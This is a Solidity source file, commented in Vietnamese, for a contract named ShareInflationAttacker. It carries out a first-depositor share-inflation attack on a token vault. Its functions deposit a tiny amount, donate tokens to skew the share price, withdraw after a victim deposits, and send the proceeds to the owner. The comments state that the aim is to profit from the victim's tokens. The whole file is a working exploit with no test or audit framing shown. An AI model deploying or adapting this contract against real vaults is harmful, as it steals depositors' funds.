// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit(uint256 amount) external;
    function withdraw(uint256 shareAmount) external;
    function shares(address user) external view returns (uint256);
    function totalShares() external view returns (uint256);
    function token() external view returns (address);
}

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

/**
 * @title ShareInflationAttacker
 * @notice Contract khai thác lỗ hổng First Depositor / Share Inflation Attack
 * @dev Chiến lược:
 * 1. Attacker deposit 1 wei để nhận 1 share
 * 2. Attacker donation (transfer trực tiếp) một lượng lớn token vào vault
 * 3. Victim deposit, do tỷ lệ share/token bị méo, victim nhận ít share hơn giá trị thực
 * 4. Attacker withdraw và kiếm lời từ phần token của victim
 */
contract ShareInflationAttacker {
    IVault public targetVault;
    IERC20 public token;
    address public owner;
    
    constructor(address _vault) {
        targetVault = IVault(_vault);
        token = IERC20(targetVault.token());
        owner = msg.sender;
    }
    
    /**
     * @dev Bước 1: Deposit cực nhỏ để có share đầu tiên
     */
    function step1_InitialDeposit(uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        require(targetVault.totalShares() == 0, "Vault already has shares");
        
        token.approve(address(targetVault), amount);
        targetVault.deposit(amount);
    }
    
    /**
     * @dev Bước 2: Donation - chuyển trực tiếp token vào vault để inflate share price
     * Điều này làm méo tỷ lệ shares/tokens
     */
    function step2_Donation(uint256 donationAmount) external {
        require(msg.sender == owner, "Not owner");
        token.transfer(address(targetVault), donationAmount);
    }
    
    /**
     * @dev Bước 3: Sau khi victim deposit, attacker withdraw để lấy lợi nhuận
     */
    function step3_WithdrawProfit() external {
        require(msg.sender == owner, "Not owner");
        uint256 shares = targetVault.shares(address(this));
        require(shares > 0, "No shares to withdraw");
        
        targetVault.withdraw(shares);
    }
    
    /**
     * @dev Rút tất cả token về owner
     */
    function withdrawAll() external {
        require(msg.sender == owner, "Not owner");
        uint256 balance = token.balanceOf(address(this));
        token.transfer(owner, balance);
    }
    
    /**
     * @dev Kiểm tra thông tin
     */
    function getInfo() external view returns (
        uint256 attackerShares,
        uint256 attackerTokenBalance,
        uint256 vaultTotalShares,
        uint256 vaultTokenBalance
    ) {
        attackerShares = targetVault.shares(address(this));
        attackerTokenBalance = token.balanceOf(address(this));
        vaultTotalShares = targetVault.totalShares();
        vaultTokenBalance = token.balanceOf(address(targetVault));
    }
}
